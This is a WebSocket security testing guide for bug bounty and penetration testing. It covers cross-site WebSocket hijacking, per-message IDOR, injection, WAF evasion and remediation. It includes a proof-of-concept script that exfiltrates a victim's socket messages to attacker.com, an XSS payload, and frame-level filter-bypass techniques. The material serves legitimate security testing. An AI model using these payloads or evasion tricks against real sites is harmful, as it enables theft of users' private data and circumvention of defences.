# WebSocket Security

## Overview
WebSockets (`ws://`/`wss://`) provide full-duplex channels that often bypass the authorization and input-validation discipline applied to normal HTTP endpoints. Key issues: **Cross-Site WebSocket Hijacking (CSWSH)**, missing authorization on messages, and classic injection delivered over the socket.

---

## Why It Happens
- The WebSocket handshake is a normal HTTP request — if it authenticates only via cookies with no CSRF-style `Origin` check, any site can open an authenticated socket (CSWSH)
- Per-message authorization is skipped ("the connection is already authenticated")
- Messages are trusted and passed into DOM sinks, queries, or commands
- No origin validation on the `Upgrade` request
- Tokens passed in the URL (logged, leakable)

---

## Testing Mindset
- Treat the handshake like a CSRF target: **is it protected by anything other than cookies?** If not → CSWSH.
- Treat each message like an HTTP request: authorization, IDOR, injection all apply per-message.
- Watch for actions over the socket that the HTTP API would have authorized but the socket doesn't.
- Messages feeding the DOM → DOM XSS; feeding queries → SQL/NoSQL injection.

---

## Where To Test
- Chat, notifications, live dashboards, collaborative editors
- Trading / real-time price or order feeds
- Any `wss://` connection in DevTools → Network → WS
- Handshake endpoints (`/socket.io/`, `/ws`, `/cable`)
- Messages that trigger server actions (subscribe, send, update)

---

## Testing Methodology

### Step 1 — Map the Socket
- DevTools → Network → WS: capture the handshake request and the message format (JSON frames, event names, IDs).

### Step 2 — Test CSWSH (Cross-Site WebSocket Hijacking)
- Check the handshake for CSRF protection beyond cookies (a token header/param). If only cookies authenticate:
```html
<script>
  var ws = new WebSocket("wss://target.com/ws");
  ws.onopen = () => ws.send('{"action":"getMessages"}');
  ws.onmessage = e => fetch("https://attacker.com/?d=" + btoa(e.data));
</script>
```
- Host this off-origin; if the victim's browser opens an authenticated socket and you receive their data → CSWSH confirmed.

### Step 3 — Test Origin Validation
- Replay the handshake with a forged/absent `Origin` header; if accepted, the server isn't validating origin.

### Step 4 — Per-Message Authorization / IDOR
- Over an authenticated socket, send messages referencing **other users'** objects:
```json
{"action":"getConversation","id":<other_user_id>}
```
- If you receive their data, it's a WebSocket IDOR.

### Step 5 — Message Injection
- Inject into message fields and watch sinks:
  - DOM XSS: `{"msg":"<img src=x onerror=alert(1)>"}` rendered in another client
  - SQL/NoSQL: operator/quote payloads in queried fields
  - Command/template injection where messages drive server actions

### Step 6 — Token Handling
- Check if the token is in the URL (leaks via logs/referer), whether it expires, and whether messages are accepted after logout.

---

## Filter / WAF / Validation Bypass

WAFs frequently inspect the handshake but not individual frames; validation applied on the HTTP API may be absent on the socket.

- **Frame-level evasion**: payloads blocked on HTTP often pass over WS because the WAF doesn't parse frames — re-test blocked injections through the socket.
- **Origin spoofing**: forge/omit `Origin`, or use `null`/an allowlisted subdomain you control, to pass a weak handshake check.
- **Protocol/subprotocol tricks**: set `Sec-WebSocket-Protocol` to a value that routes to a less-guarded handler.
- **Message encoding**: base64/JSON-nested payloads, split across frames, or binary frames to dodge inspection.
- **Fragmentation**: send a payload across multiple WS fragments so no single frame matches a signature.
- **Transport fallback**: socket.io/SockJS long-polling fallback may reach a different (unfiltered) code path than the raw WS.

---

## Practical Test Cases
- Off-origin CSWSH PoC exfiltrating the victim's messages
- Handshake replay with forged `Origin`
- Cross-user object request over the socket (IDOR)
- `<img src=x onerror=alert(1)>` in a chat message (stored DOM XSS)
- SQL/NoSQL operator payloads in queried message fields
- Re-send a message after logout to test session invalidation

---

## Burp Suite Testing
- **Proxy → WebSockets history**: view, intercept, and edit frames.
- **Repeater (WebSocket)**: resend/modify individual messages.
- Capture the handshake, send to Repeater, strip the `Origin`/token to test validation.
- Intruder-style fuzzing of message fields via the WS Repeater.

---

## Automation Ideas
- `wsrepl` / custom Python `websockets` scripts for fuzzing frames.
- Scripted CSWSH PoC generation from a captured handshake.
- Grep JS bundles for `new WebSocket(` and message handlers to map the protocol.

---

## Common Developer Mistakes
- Authenticating the handshake with cookies only (no origin/token check) → CSWSH
- Authorizing the connection once but never the individual messages
- Rendering message content into the DOM without encoding
- Not invalidating sockets on logout/password change

---

## Real Bug Bounty Scenarios
- **CSWSH → data theft**: off-origin page reads the victim's private chat/feed.
- **WebSocket IDOR**: message with another user's ID returns their conversation.
- **Stored DOM XSS via chat**: message rendered unescaped in all participants' clients.
- **Order/trade manipulation**: unauthorized action messages accepted over the socket.

---

## Chaining Opportunities
- **CSWSH + sensitive feed** = full read of the victim's real-time data.
- **WS XSS + ATO**: stolen session/token from a chat-delivered payload.
- **WS IDOR + info disclosure**: enumerate other users' records.
- **WS injection + SQL/NoSQL**: injection reaching the DB over the socket.

---

## Reporting Notes
- **Impact**: show the cross-origin data read (CSWSH) or the cross-user/action result, not just "no origin check".
- **Evidence**: the off-origin PoC + received victim data (test accounts), or the frame showing another user's data.
- **Severity**: P1–P2 for CSWSH leaking sensitive data or WS-driven ATO; P2–P3 for scoped IDOR/injection.
- **Remediation**: validate `Origin` on the handshake, require a CSRF-style token, authorize **every** message, encode output, invalidate sockets on logout.

---

## References
- [PortSwigger — WebSocket security](https://portswigger.net/web-security/websockets)
- [PortSwigger — Cross-site WebSocket hijacking](https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking)
- [OWASP — WSTG WebSockets](https://owasp.org/www-project-web-security-testing-guide/)
- [PayloadsAllTheThings — Web Sockets](https://github.com/swisskyrepo/PayloadsAllTheThings)
